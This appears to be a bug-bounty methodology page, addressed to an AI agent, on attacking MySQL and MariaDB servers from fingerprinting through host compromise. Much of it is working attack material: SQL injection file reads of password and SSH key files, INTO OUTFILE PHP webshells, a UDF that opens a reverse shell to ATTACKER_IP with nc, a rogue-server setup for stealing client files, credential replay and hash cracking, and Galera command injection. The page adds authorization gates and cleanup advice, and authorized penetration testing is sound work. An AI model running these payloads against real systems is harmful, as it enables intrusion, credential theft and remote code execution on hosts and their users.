---
technology: "MySQL"
kind: bug-bounty-methodology
audience: ai-agent
family: databases
version: "1.1"
source: "corpus-mined (84 writeups, pass 1 2026-11-12) + upstream-verified (MySQL/MariaDB docs, NVD, GHSA, CSA/Ubuntu advisories, Oracle CPU 2025, Rapid7)"
provenance: "corpus-grounded: 85 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enrichment 2026-12-03: deepened every phase to the FastAPI methodology standard (preconditions, expected outputs, decision points, evidence capture), added where-the-money-is triage, VULNERABLE/SECURE code pairs, scope/noise discipline, a current-year verified CVE table, a falsifiable-claims closeout, and a References trail. Sources consulted: dev.mysql.com reference manual (secure_file_priv, native/caching_sha2 pluggable auth, LOAD DATA LOCAL), MariaDB KB, Ubuntu USN-8536-1, Singapore CSA AL-2026-078 / AL-2026-144, GHSA-m5gf-432r-g5jw, Oracle MySQL blog (9.0 auth removal), NVD/ZDI (CVE-2025-13699), Rapid7, Oracle CPU Jul/Oct 2025."
---

# MySQL bug-bounty methodology (protocol family: MySQL / MariaDB)

Companion overview: [[mysql]]; MariaDB-specific defaults: [[mysql-mariadb]].

**Audience & rules of engagement.** Bug-bounty hunters and red teamers under written authorization. A SQL foothold on MySQL/MariaDB is a foothold on the *host* — `FILE` reads and writes, UDF command execution, rogue-server client theft, and cluster SST injection all cross the data-plane/host-plane boundary. That power is exactly why every technique below is **single-connection, low-volume, and evidence-first**, and why every state-changing step (file writes, `CREATE FUNCTION`, `do_system`, any `INTO OUTFILE`/`DUMPFILE`) is gated behind an explicit go/no-go. Do not brute-force at scale, do not drop or alter application data, and do not plant persistence you cannot cleanly remove. Prove impact with the *smallest* artifact that settles the claim.

Threat model: you enter through (a) an exposed 3306 or app SQLi, (b) a web config leak, or (c) a shell on the host. Every phase below assumes the previous one's outputs.

## Where the money is (triage priority)

Work top-down on a fresh target; the first row you can satisfy is usually the whole engagement.

| Priority | Class | Typical MySQL/MariaDB shape | Typical severity |
|---|---|---|---|
| 1 | **Credential reuse** SQL↔SSH↔panels | web-config DB creds replayed against SSH / admin panels / other apps on the box | Critical |
| 2 | **SQLi → file write → RCE** | `FILE` priv + writable web root or plugin dir; MariaDB's empty `secure_file_priv` makes this routine | Critical |
| 3 | **Passwordless / default root** | blank-password `root`, `unix_socket` (`sudo mysql`), `MYSQL_ROOT_PASSWORD=` in env | High–Critical |
| 4 | **SQLi → file read** | `load_file()` of app source, SSH keys, `/proc/self/environ` → more creds | High |
| 5 | **Rogue-server client file theft / hash capture** | app connects to an attacker-chosen DB host (installer, SSRF-able `host` param, Adminer) | High |
| 6 | **UDF command execution** | SQL root + writable `@@plugin_dir` → `CREATE FUNCTION ... SONAME` | Critical |
| 7 | **Hash dump → crack → reuse** | `mysql.user` native (double-SHA1) hashes → crack → replay | High |
| 8 | **Cluster SST command injection (Galera)** | `wsrep`-enabled MariaDB; joiner/donor parameter injection (2026 CVE cluster) | Critical |
| 9 | **Auth-bypass CVE-2012-2122** | legacy SSE-compiled distro builds only | Critical (if present) |
| 10 | **Exposed 3306 / info disclosure** | `bind-address 0.0.0.0`, version banner, verbose auth errors | Low–Med (amplifier/recon) |

Phase 0 fingerprints the fork (it decides which rows apply); Phases 1–2 harvest credentials and enumerate privilege; Phases 3–4 are where most payouts land; Phase 5 is the post-shell sweep. The single most important branch: **MariaDB vs Oracle MySQL ≥ 8.0** — it flips `secure_file_priv`, the default auth plugin, and the entire CVE lineage.

## Phase 0 — Fingerprint

**Precondition:** network reach to 3306, an SQLi oracle, or a config leak. **Goal:** read the version string before anything else — it chooses your whole playbook.

```bash
nmap -sV -p 3306 198.51.100.x          # banner gives fork+version+distro
mysql -h 198.51.100.x -u nobody        # handshake error leaks version/client caps
```

Expected shapes (capture verbatim — this is your baseline and your CVE-gating evidence):

```
# nmap
3306/tcp open  mysql  MariaDB (unauthorized)
|_mysql-info: Version: 5.5.5-10.11.6-MariaDB-0+deb12u1   # fork + branch + distro packaging

# mysql CLI, blocked by host-ACL but version still leaks in the pre-auth handshake / error
ERROR 1130 (HY000): Host '198.51.100.50' is not allowed to connect to this MariaDB server
# or, reached but rejected:
ERROR 1045 (28000): Access denied for user 'nobody'@'198.51.100.50' (using password: NO)
```

From SQLi: `SELECT @@version, @@version_comment, @@datadir, @@basedir`.

**Decision point (the fork fork):**
- `10.x`/`11.x`-MariaDB, or the `5.5.5-` compat prefix, or prompt `MariaDB [(db)]>` → **MariaDB**. File R/W odds are high (`secure_file_priv` empty default); `unix_socket` root likely on deb/Ubuntu; native-password hashes crackable. Jump to Phase 3 the moment you have `FILE`.
- `8.0.x`/`8.4.x`/`9.x`-MySQL → **Oracle MySQL**. `secure_file_priv` jailed to `/var/lib/mysql-files` or `NULL`; default auth is `caching_sha2_password`; `mysql_native_password` is **disabled by default in 8.4** (`--mysql-native-password` to re-enable) and was dropped as a built-in in 9.0 — so file ops via SQLi are mostly dead and captured handshakes are far harder to crack. Pivot to credential attacks.
- `Percona`, `-cll-lve`, `-log` suffixes → Percona/cPanel; treat as MySQL-line for CVEs, common on shared hosting.
- Version string embeds the packaging OS (`-0ubuntu0.22.04`, `+maria~bionic`, `-deb12`) → tells you plugin-dir layout, auth default, and which distro patch train applies. **MariaDB 10.x is NOT MySQL 8.x** — never carry a MySQL-8 CVE onto a MariaDB target or vice versa.

**Evidence to capture:** the raw banner/handshake, the `@@version`/`@@version_comment` row, and a note of the fork decision with its consequence. One connection; no brute force here.

## Phase 1 — Authentication attacks

**1.1 Defaults and blanks.** Try in order: `root` with no password (legacy/lazy installs), `root` with app-leaked passwords, app usernames (`drupal`, `wordpressuser`, `cactiuser`, `mmuser`, `laravel`...). CLI shape:

```bash
mysql -u root -h 198.51.100.x -p''     # blank
mysql -u root -p'P@ssw0rd!' -h 198.51.100.x
```
Expected success is the prompt itself — capture it:
```
Welcome to the MariaDB monitor.  Commands end with ; or \g.
MariaDB [(none)]>
```
Local shell as root on MariaDB deb/10.4+: `sudo mysql` — unix_socket takes you in with no password at all. The tell is in `mysql.user`:
```sql
SELECT user, host, plugin FROM mysql.user WHERE plugin IN ('unix_socket','auth_socket');
-- a root row with unix_socket means: OS root = DB root, no password anywhere
```

**Noise discipline:** a *handful* of well-chosen pairs, not a dictionary. Stuffing `root`/rockyou at 3306 is loud, locks accounts, and is rarely in scope — prefer the credential sourcing in 1.2, which is both quieter and higher-yield. If brute force is explicitly authorized, cap concurrency and rate, name the tool and settings in the report, and stop at first success.

**1.2 Credential sourcing (the highest-yield phase on LAMP).** Grep the host/webroot for connection strings before brute-forcing anything:

```
wp-config.php        define('DB_PASSWORD', '...');     # WordPress
.env / *.env         DB_PASSWORD=...  MYSQL_ROOT_PASSWORD=...
config.php, db.php   $dbpass / mysqli_connect(...)
~/my.cnf, /root/.my.cnf                                # password= lines
/etc/mysql/debian.cnf                                  # debian-sys-maint creds
jdbc:mysql:// / jdbc:mariadb:// URLs in app configs
docker-compose.yml / Dockerfile ENV                    # MYSQL_ROOT_PASSWORD=
```
Replay each found pair against: the DB, SSH, admin panels, other apps on the box. Password reuse across SQL↔SSH is the single most common full-compromise chain in the field.

The replay ladder, explicit:
```bash
mysql -u <user> -p'<pass>' -h 198.51.100.x            # 1. the DB itself
ssh <user>@198.51.100.x                               # 2. same pair over SSH
# 3. the pair (and its username as email) against every admin panel / app on the box
```
**Evidence:** the config path + line you read it from, and the *successful* reuse (prompt / shell banner / authenticated panel), redacting the secret to its first and last char. One attempt per service — a found password does not need a spray to prove reuse.

**1.3 Version-gated bypass.** CVE-2012-2122 (MySQL 5.1.x<5.1.63 / 5.5.x<5.5.24 / 5.6.x<5.6.6; MariaDB 5.1.x<5.1.62 / 5.2.x<5.2.12 / 5.3.x<5.3.6 / 5.5.x<5.5.23; distro builds with SSE-optimized memcmp):

```bash
for i in $(seq 1 1000); do mysql -u root --password=wrong -h 198.51.100.x 2>/dev/null && break; done
```
~1/256 per attempt — a thousand iterations is near-certain. Skip on official/Oracle builds (not vulnerable). **Gate:** only run the loop once Phase 0 shows an in-range legacy branch; on a patched server this is a thousand pointless failed logins in the auth log. Evidence is the resulting `root` prompt plus the branch number that gates it.

**1.4 Hash cracking.** Dumped `mysql.user` password columns: MySQL/MariaDB native = double-SHA1, 20 bytes. Hashcat mode 300 (`mysql-sha1`) or John's `$mysqlna$` format. A captured native-password handshake (Phase 4) formats as `$mysqlna$<salt-hex>*<hash-hex>`.

```bash
hashcat -m 300 hashes.txt rockyou.txt      # mysql.user native double-SHA1 (the leading '*' is part of the hash)
john --format=mysql-sha1 hashes.txt        # same corpus
```
Decision: `caching_sha2_password` rows (MySQL 8.0 default) are *not* mode 300 — they are far costlier to crack and usually not worth the GPU time; prioritise native rows. Offline only; cracking is not a server action, so no volume concern on the target — but the *source* dump must have come from an authorized read.

## Phase 2 — Post-auth enumeration

**Precondition:** any authenticated session (even low-priv). **Goal:** map privilege, the file-op gates, and where creds live — before you touch the filesystem.

```sql
SELECT @@version, @@secure_file_priv, @@plugin_dir, @@datadir;
SHOW VARIABLES LIKE '%plugin%';
SELECT user, host, plugin FROM mysql.user;        -- unix_socket? native? where can accounts connect from
SHOW GRANTS FOR CURRENT_USER();                   -- FILE? SUPER? GRANT?
SELECT * FROM mysql.func;                          -- UDF backdoor / prior-attacker persistence
SHOW DATABASES; USE <appdb>; SHOW TABLES;         -- hunt users/creds/sessions tables
```
Read the three gates and branch:

| Reading | Meaning | Next |
|---|---|---|
| `@@secure_file_priv` = `''` (empty) | filesystem is **in scope** anywhere the daemon can write (MariaDB default) | Phase 3.1/3.2 |
| `@@secure_file_priv` = `/var/lib/mysql-files` | file ops confined to one dir (MySQL ≥5.7 default) | writes only land there — useful only with an LFI |
| `@@secure_file_priv` = `NULL` | `load_file`/`INTO OUTFILE` **dead** | pivot to creds / rogue server |
| `SHOW GRANTS` lists `FILE` | you can read/write host files | Phase 3 |
| `SHOW GRANTS` lists `SUPER`/`GRANT`/all | privilege escalation and UDF viable | Phase 3.3 |
| `mysql.func` non-empty on a box you didn't just own | **prior attacker persistence** | report it; check `exec_cmd`/`do_system` rows |

Hunt order inside app DBs: `users`/`accounts` (hashes → crack → reuse), password-manager/key tables, email fields (phishing/SSO), API keys. **Evidence:** the grants row, the `secure_file_priv` value, and a *count* (not a dump) of sensitive tables — `SELECT COUNT(*) FROM users` proves access without exfiltrating the table.

## Phase 3 — Filesystem via SQL (needs FILE privilege)

**3.1 Read (gate: `secure_file_priv` empty on MariaDB; jailed/NULL on MySQL ≥5.7):**

```sql
UNION SELECT 1,load_file('/etc/passwd'),3
UNION SELECT 1,load_file('/etc/nginx/sites-enabled/default'),3
UNION SELECT 1,load_file('C:/Windows/win.ini'),3          -- Windows target
```
High-value reads: app source (`/var/www/html/index.php` — usually reveals DB creds in cleartext), `~/.ssh/id_rsa`, `/proc/self/environ`, `C:/XAMPP/htdocs/...`.

Expected: the file contents inline in the response column. `NULL` back means one of — no `FILE` priv, `secure_file_priv` excludes the path, the daemon user can't read the file, or the file is >`@@max_allowed_packet`. Distinguish with a known-readable control (`load_file('/etc/hostname')`): if the control returns and the target is `NULL`, it's permissions/path, not privilege. **Evidence:** one targeted read that proves impact (e.g. the first lines of `/etc/passwd`, or the DB password line from the app's own source), not a bulk directory sweep.

**3.2 Write — webshell via `INTO OUTFILE`:**

```sql
UNION SELECT 1,'<?php system($_REQUEST["cmd"]); ?>',3 INTO OUTFILE '/var/www/html/shell.php'-- -
100 union select 1,2,'<?php phpinfo(); ?>' into outfile '/srv/app/public/test.html';-- -
test' LIMIT 1 INTO OUTFILE 'C:\\inetpub\\wwwroot\\product-453.php' LINES TERMINATED BY ...  -- Windows/IIS
```
Rules: the daemon user (`mysql`) must be able to create the file (new file only — no overwrite), the path must clear `secure_file_priv`, and the web server must serve that dir. `/var/lib/mysql` is always daemon-writable — useful when a local-file-include (`?page=/var/lib/mysql/shell`) later executes it. Base64-wrap the payload to survive quoting:

```sql
select '<?php system("echo <b64-payload>|base64 -d|bash"); ?>' INTO OUTFILE '/var/lib/mysql/shell.php';
```

**State-change gate:** `INTO OUTFILE` writes a new file on the target host — confirm it is in scope and reversible before firing. Prefer a *benign marker* first (a unique string into a `.txt` under the web root), fetch it over HTTP to prove the write+serve chain, then — only if RCE is in scope — escalate to the PHP payload. **Clean up** every file you drop and list them in the report. Evidence: the `INTO OUTFILE` statement, the HTTP fetch of the marker (status 200 + your string), and the removal step.

Two current-year `FILE`-primitive techniques worth adding to the write playbook (MariaDB; verify the branch — see the CVE table):

- **FILE-check bypass via subquery-only `FROM` (CVE-2026-44173).** MariaDB failed to enforce the `FILE` privilege when a `SELECT ... INTO OUTFILE`/`INTO DUMPFILE` statement's `FROM` clause contained **only subqueries** — an authenticated non-`FILE` user could write files to unintended locations. If `SHOW GRANTS` shows no `FILE` but the branch is vulnerable, test a subquery-sourced `INTO OUTFILE` before concluding writes are impossible.
- **Startup dot-file / env injection (CVE-2026-107814 / -107818).** With `FILE` (and a `secure_file_priv` that permits the target dir), writing a `.bash_profile`/`.bashrc` into the `mysql` account's `$HOME` (`/var/lib/mysql`) runs attacker commands the next time an admin opens a login shell for that account; writing into `/run/mysqld` can inject attacker-controlled environment into the restarted service. These are "write-to-code-execution-later" chains — report the dropped file as the artifact; do not wait around escalating on a live target.

**3.3 UDF command execution** (SQL root + plugin-dir write). Discover the dir, compile off-platform, ship it in via a blob table:

```bash
gcc -g -c raptor_udf2.c && gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```
```sql
CREATE TABLE foo(line blob);
INSERT INTO foo VALUES(load_file('/tmp/raptor_udf2.so'));
SELECT * FROM foo INTO DUMPFILE '/usr/lib/x86_64-linux-gnu/mariadb19/plugin/raptor_udf2.so';  -- @@plugin_dir
CREATE FUNCTION do_system RETURNS integer SONAME 'raptor_udf2.so';
SELECT do_system('nc ATTACKER_IP 9001 -e /bin/sh');       -- runs as the mysql user
```
(mysql-user home `/var/lib/mysql` is the follow-up: drop an SSH `authorized_keys` there via `do_system`.) Reverse reading: `SELECT * FROM mysql.func` on an already-rooted box exposes attacker UDF persistence (e.g. `exec_cmd` via `libmysql.so`).

**State-change gate:** this is full RCE as the `mysql` user and it installs a persistent `CREATE FUNCTION`. Fire it only when RCE is in scope, prove it with a *non-destructive* command (`do_system('id > /tmp/poc_<rand>.txt')` then read the file back via `load_file`), then **remove** the function (`DROP FUNCTION do_system`), the blob table, and the `.so`. Evidence: the `@@plugin_dir` reading, the `CREATE FUNCTION` statement, the `id` output, and the full teardown.

## Phase 4 — Rogue server: attack the client side

The server, not the client, chooses the file in `LOAD DATA LOCAL INFILE` (documented in the MySQL manual's "Security Considerations for LOAD DATA LOCAL"). Two operational shapes:

**4.1 Read files off a connecting client.** When an app connects to a MySQL host *you control* (SSRF-able host parameter, configurable DB host in an installer, Adminer-style universal client), run a rogue MySQL server (rogue-mysql-server / RogueSQL.py, MySQL::init) and request client-side files (`/etc/passwd`, app configs, SSH keys). Historically blocked by modern `local_infile=OFF` defaults — but the connection attempt still leaks the handshake.

Operational shape and expected signal:
```
# attacker: rogue server listening on 3306, configured to request /etc/passwd
# target app: "test connection" against DB host ATTACKER_IP
# rogue server log on a vulnerable client:
[*] Client connected, sending auth challenge
[*] LOCAL INFILE request honored -> received 1.2 KB of /etc/passwd
```
A client with `local_infile` disabled simply completes auth and never ships the file — you still captured the handshake (4.2). **Evidence:** the rogue-server log line showing the file bytes, plus the exact app action (installer step, API parameter) that pointed the client at you. Request one small, non-sensitive file to prove the primitive; do not harvest a client's whole filesystem.

**4.2 Capture and crack the auth hash.** Even a rejected login from the real client hands you the native-password scramble. Wireshark the handshake, assemble `$mysqlna$<salt-hex>*<hash-hex>`, crack with John. A web app that lets you point its DB connection at your box (e.g. an installer step, an internal API with a `host` parameter) is the trigger; force the auth plugin with `--default-auth=mysql_native_password` when the app pins it.

Note the modern limiter: if the client negotiates `caching_sha2_password` (MySQL 8.0+ default), you get no crackable native scramble — only native-password clients (overwhelmingly MariaDB, and MySQL explicitly configured for it) yield a mode-300 hash. **Evidence:** the pcap, the assembled `$mysqlna$` string, and the crack result — never the victim's cleartext password in the clear in the report.

**4.3 Server-side LOAD DATA via a web client.** Where the app itself is the client (Adminer on the target), `LOAD DATA LOCAL INFILE '/var/www/html/index.php' INTO TABLE t FIELDS TERMINATED BY "\n"` reads files through the *web server's* privileges — bypasses PHP `open_basedir` on the SQL connection path (read `../`-relative to the app dir). Modern servers refuse unless `local_infile=ON` both sides (the "loading local data is disabled" error). Evidence: the loaded rows containing the file contents, and the Adminer/phpMyAdmin URL that executed them.

## Phase 4.5 — Clustered MariaDB: SST command injection (Galera)

**Precondition:** the target runs MariaDB with Galera (`wsrep`) enabled — check `SHOW VARIABLES LIKE 'wsrep_on'` (`ON`), a `wsrep_provider` path, or a 4567/tcp cluster port alongside 3306. A 2026 advisory cluster turned State Snapshot Transfer (SST) into a command-execution surface; these are high-severity and fork-specific.

| Vector | Mechanism | Who triggers it |
|---|---|---|
| `wsrep_notify_cmd` + joiner node name (CVE-2026-49261, CNA CVSS 10.0) | shell metacharacters embedded in a joiner node's name are executed when `wsrep_notify_cmd` is set | a joiner you can name/introduce into the cluster |
| rsync SST joiner→donor (CVE-2026-48163, CVSS 8.0) | a malicious joiner sends unvalidated parameters interpolated into the donor's command line | cluster-adjacent attacker (rsync SST method) |
| `wsrep_sst_receive_address` / `wsrep_sst_donor` (CVE-2026-48165, CVSS 8.0) | a high-privileged DB user sets these globals to shell-command values run as the `mariadbd` uid | authenticated high-priv user |
| mariabackup SST (CVE-2026-44168) | joiner parameters unvalidated → shell execution on the donor | cluster-adjacent attacker |

Affected branches (all four): 10.6.1–<10.6.27, 10.11.1–<10.11.18, 11.4.1–<11.4.12, 11.8.1–<11.8.8, and 12.3.1. **This is live-cluster command execution — gate it hard:** cluster-state manipulation can break replication and take the service down, so confirm an authorized, non-production target (or a maintenance window) before introducing a joiner or setting SST globals. The lowest-risk proof is the authenticated-user `wsrep_sst_*` global path with a benign command (`id`/touch a marker file) run as `mariadbd`. Evidence: the version/branch (gates the CVE), the exact global you set or the joiner name, and the benign command's output. Workaround to cite in remediation: disable `wsrep_notify_cmd`, patch to the fixed branch.

## Phase 5 — Host-side, post-shell

**Precondition:** a shell on the host (from any prior phase). **Goal:** harvest what the box actually serves, and the creds that back it.

```
/var/lib/mysql/            datadir (offline attack if you can copy it — [[mysql-mariadb]] §2)
/var/log/mariadb/ | /var/log/mysql/    logs: queries, restarts, plugin loads
~/.mysql_history           raw SQL history (creds, tables of interest); often symlinked /dev/null
/etc/mysql/**              config tree: bind-address, plugin-load, debian.cnf
cron/backup scripts        mysqldump -u root without -p ⇒ creds in /root/.my.cnf
```

Expected high-value hits and what to do with them:
```bash
cat /etc/mysql/debian.cnf            # debian-sys-maint user + password → full local DB access, no app creds needed
grep -r password /etc/mysql/         # plugin-load, bind-address, stray creds
cat /root/.my.cnf 2>/dev/null        # [client] password= used by passwordless mysqldump crons
cat ~/.mysql_history                 # prior operators' SQL — often literal CREATE USER ... IDENTIFIED BY '...'
```

**Backup-path RCE (CVE-2025-13699).** `mariadb-dump` had a path-traversal flaw: a view whose name carries traversal sequences causes dump output to be written to an attacker-chosen location, leading to code execution when the dump runs. On a box where an authenticated user can create/rename a view and a **privileged backup cron runs `mariadb-dump`** (the near-universal pattern), that is a privilege-escalation chain from DB-user to whoever runs the backup. Evidence: the crafted view name, the cron/script that invokes `mariadb-dump`, and the resulting written file — do not aim the write at anything you cannot restore.

**Evidence/cleanup:** copy configs and history out read-only; if you copy the datadir for an offline attack, note its size and handle it as sensitive customer data. Any account or view you create for a PoC gets dropped and listed in the report.

## Decision summary

| You have | Fastest path |
|---|---|
| SQLi + MariaDB banner | Phase 3.1/3.2 immediately (`secure_file_priv` empty) |
| SQLi + MySQL 8 banner | file ops likely dead; Phase 1.2-style cred hunt via other reads |
| Leaked web config creds | Phase 1.2 replay ladder (DB → SSH → panels) |
| Low-priv DB session, no FILE | Phase 2 enum; test CVE-2026-44173 subquery `INTO OUTFILE`; hunt app-DB creds |
| SQL root + writable plugin dir | Phase 3.3 UDF → RCE as mysql user |
| Shell only | Phase 5 config/history harvest; `sudo mysql` on MariaDB; backup-cron CVE-2025-13699 |
| App connects to attacker-chosen DB host | Phase 4 rogue server |
| MariaDB + Galera/wsrep enabled | Phase 4.5 SST injection (authorized/maintenance only) |
| Legacy SSE distro build in range | Phase 1.3 CVE-2012-2122 loop |

## App-side injection that reaches the daemon (code pairs)

Most SQLi against MySQL targets is an application escaping/parameterization failure — the daemon is only as safe as the code that builds its queries. Two failure modes worth recognizing because they defeat defenders who *thought* they were safe:

```php
// VULNERABLE — string interpolation, no parameterization
$q = "SELECT * FROM users WHERE name = '" . $_GET['name'] . "'";
$db->query($q);                       // name=' OR '1'='1  → auth bypass / dump

// VULNERABLE — escaping on a GBK/big5 connection (CVE-2026-44172 class):
// mysql_real_escape_string mishandled big5, so a crafted multibyte sequence
// survives escaping and reintroduces a quote.
mysqli_set_charset($db, 'big5');
$name = mysqli_real_escape_string($db, $_GET['name']);   // still injectable on vulnerable builds
$db->query("SELECT * FROM users WHERE name = '$name'");

// SECURE — parameterized query; the value never becomes SQL structure
$stmt = $db->prepare('SELECT * FROM users WHERE name = ?');
$stmt->bind_param('s', $_GET['name']);
$stmt->execute();
```

The defender's lesson (and your reporting hook): escaping is charset-dependent and historically buggy; **prepared statements are the only robust control**. When you find SQLi, the remediation paragraph points here — not at "add more escaping."

## CVE quick table (verified; current-year weighted)

Techniques are the product — these rows matter because they *define a live method or gate*, not as archaeology. Version-gate every attempt against Phase 0's banner.

| Fork | CVE | Problem (attacker view) | Branch / fix |
|---|---|---|---|
| MariaDB (Galera) | CVE-2026-49261 | `wsrep_notify_cmd` executes shell commands embedded in a joiner node name — cluster command injection | affected 10.6/10.11/11.4/11.8/12.3; fixed 10.6.27, 10.11.18, 11.4.12, 11.8.8, 12.3.2 |
| MariaDB (Galera) | CVE-2026-48163 | rsync SST: malicious joiner interpolates unvalidated params into the donor's command line | same branches; fixed 10.6.27 / 10.11.18 / 11.4.12 / 11.8.8 |
| MariaDB (Galera) | CVE-2026-48165 | high-priv user sets `wsrep_sst_receive_address`/`wsrep_sst_donor` to shell commands run as `mariadbd` | same branches/fixes |
| MariaDB | CVE-2026-44173 | `FILE` privilege not checked when `SELECT ... INTO OUTFILE/DUMPFILE` `FROM` is only subqueries → unprivileged file write | fixed in the USN-8536-1 train (≥ 11.8.6-5ubuntu0.1 on Ubuntu 26.04); check your branch |
| MariaDB | CVE-2026-44172 | `mysql_real_escape_string()` mishandles big5 charset → SQL injection despite escaping | same train |
| MariaDB | CVE-2026-44171 | mbstream (backup) fails to validate paths when unpacking → write outside target dir | same train |
| MariaDB | CVE-2026-107814 | `FILE`-priv user writes `.bash_profile`/startup files into `$HOME` → runs when admin opens the mysql account's login shell | 10.6/10.11/11.4/11.8/12.3/13.0 branches; patch promptly |
| MariaDB | CVE-2026-107818 | `FILE`-priv user creates `/run/mysqld` and injects env into the restarted service | same advisory (AL-2026-144) |
| MariaDB | CVE-2026-107815 | authenticated user crashes the CONNECT engine → potential code execution | same advisory |
| MariaDB | CVE-2025-13699 | `mariadb-dump` path traversal via crafted view name → RCE when a privileged backup runs | fix tracked in MDEV-37483; apply per branch |
| MySQL (Oracle) | CVE-2025-50085 | Server (InnoDB) flaw: high-priv-network attacker → DoS + unauthorized data changes | 8.0.0–8.0.42, 8.4.0–8.4.5, 9.0.0–9.3.0; fixed in Jul-2025 CPU |
| MySQL/MariaDB | CVE-2012-2122 | SSE-memcmp auth bypass: any password accepted ~1/256 tries on vulnerable distro builds | legacy branches only (Phase 1.3) |

Caveats to respect before you report: the `CVE-2026-1078xx` IDs are taken from the CSA AL-2026-144 advisory and its linked GHSA-m5gf-432r-g5jw — confirm each against NVD/GHSA before citing the bare number (the technique stands regardless of the ID); the AL-2026-144 advisory lists affected but **not fixed** versions (do not infer a fix boundary from the affected list); Galera CVSS differs by scorer (GitHub CNA 10.0 vs NVD/Red Hat lower for CVE-2026-49261 — cite the scorer); and the Oracle-MySQL 2025 rows are mostly high-privilege network DoS/integrity issues, not unauthenticated RCE — frame severity honestly. Always confirm the *deployed* package version (container images and distro backports diverge from upstream branch numbers) against the GHSA/NVD entry before asserting a target is vulnerable.

## Coverage closeout — falsifiable claims

Know when you are done, and defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked hard and could not break is evidence; a ticked checklist is not. For each, record the method, the exact query/command, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated or low-priv session reaches `root`/admin | blank/default/leaked creds, `unix_socket`, and (in-range) CVE-2012-2122 all fail (Phase 1) |
| Web-config DB creds are reused for SSH or a panel | every replay across services is rejected (Phase 1.2) |
| SQLi can read host files | `@@secure_file_priv` is `NULL` or jails the path, and no `load_file` returns content (Phase 3.1) |
| SQLi can write a web-servable or executable file | `secure_file_priv` + daemon perms + no-overwrite block every `INTO OUTFILE` path you tried, including the CVE-2026-44173 subquery bypass (Phase 3.2) |
| SQL root reaches OS command execution | plugin dir is unwritable or `CREATE FUNCTION` is denied — no UDF path (Phase 3.3) |
| A client that connects to you leaks a file or a crackable hash | `local_infile=OFF` and `caching_sha2_password` deny both the file and the native scramble (Phase 4) |
| A Galera cluster accepts injected SST parameters | branch is patched past the 2026 fixes, or wsrep is off (Phase 4.5) |
| The datadir/logs/history on the host hand over credentials | configs are permissioned, history is `/dev/null`, no passwordless `mysqldump` cron (Phase 5) |

The claim you can rarely close from outside: whether 3306 traffic crosses an internal segment in cleartext (MySQL supports TLS but many deployments don't enforce it). Name it as a deployment requirement on the customer, not a property you proved.

## Tool map (named in prose)

nmap (version detection), the `mysql` CLI and `mysqldump`/`mariadb-dump`, sqlmap (`--sql-shell`, `--file-read/--file-write`), hashcat mode 300 and John the Ripper `$mysqlna$`, Hydra/medusa for TCP auth brute force (authorized, rate-capped only), Wireshark/tshark for handshake capture, rogue-mysql-server (jib1337 fork) and RogueSQL.py, Adminer/phpMyAdmin as target-side clients, raptor_udf2 (compile with gcc), linPEAS for local privilege-escalation triage.

## Reporting

The report is the product. Structure each finding: **impact-first title** ("User-level DB account achieves OS command execution as `mysql` via UDF on `198.51.100.x:3306`"), **preconditions** (one leaked password; one low-priv session), **PoC** (copy-pasteable, one statement/command per step, expected vs actual), **evidence** (redacted response bodies, prompts, pcaps — never more data than the proof needs), and a **MySQL-specific remediation** paragraph pointing at the root cause (parameterized queries, `secure_file_priv` set, native-password retired for `caching_sha2_password`, patched branch, wsrep hardening). Clean up every file, function, user, and view you created, and list the teardown. Severity rules of thumb: SQL→RCE or cross-host credential reuse — Critical; file read of secrets or crackable hash dump — High; exposed 3306 / verbose banner — Low/Info amplifier.

## References

- MySQL Reference Manual — `secure_file_priv` / server system variables — https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html
- MySQL Reference Manual — Security Considerations for LOAD DATA LOCAL — https://dev.mysql.com/doc/refman/8.4/en/load-data-local-security.html
- MySQL 8.4 Reference Manual — Native Pluggable Authentication (disabled by default; `--mysql-native-password`) — https://dev.mysql.com/doc/refman/8.4/en/native-pluggable-authentication.html
- Oracle MySQL blog — "MySQL 9.0: it's time to abandon the weak authentication method" (native-password removal) — https://blogs.oracle.com/mysql/mysql-90-its-time-to-abandon-the-weak-authentication-method
- MariaDB Knowledge Base — Galera / wsrep system variables — https://mariadb.com/kb/en/galera-cluster-system-variables/
- Singapore CSA AL-2026-078 — Critical Vulnerabilities in MariaDB Community Server (Galera SST CVEs) — https://www.csa.gov.sg/alerts-and-advisories/alerts/al-2026-078/
- Singapore CSA AL-2026-144 — Multiple Vulnerabilities in MariaDB Server (FILE-priv, CONNECT, FRM) — https://www.csa.gov.sg/alerts-and-advisories/alerts/al-2026-144/
- CVE-2026-49261 record (Galera `wsrep_notify_cmd` command injection) — https://cve.circl.lu/cve/CVE-2026-49261
- MariaDB GHSA-m5gf-432r-g5jw (AL-2026-144 advisory cluster) — https://github.com/MariaDB/server/security/advisories/GHSA-m5gf-432r-g5jw
- Ubuntu USN-8536-1 — MariaDB vulnerabilities (CVE-2026-44171/44172/44173, Galera SST) — https://ubuntu.com/security/notices/USN-8536-1
- NVD, CVE-2025-13699 (mariadb-dump path traversal → RCE; ZDI) — https://nvd.nist.gov/vuln/detail/CVE-2025-13699
- Rapid7, CVE-2025-50085 (MySQL Server InnoDB DoS/integrity, Jul-2025 CPU) — https://www.rapid7.com/db/vulnerabilities/cve-2025-50085/
- Oracle Critical Patch Update advisories (MySQL quarterly) — https://www.oracle.com/security-alerts/
- MySQL Community Vulnerability Advisories — https://dev.mysql.com/community/vulnerability/advisories/
- CVE-2012-2122 (memcmp auth bypass) — https://nvd.nist.gov/vuln/detail/CVE-2012-2122
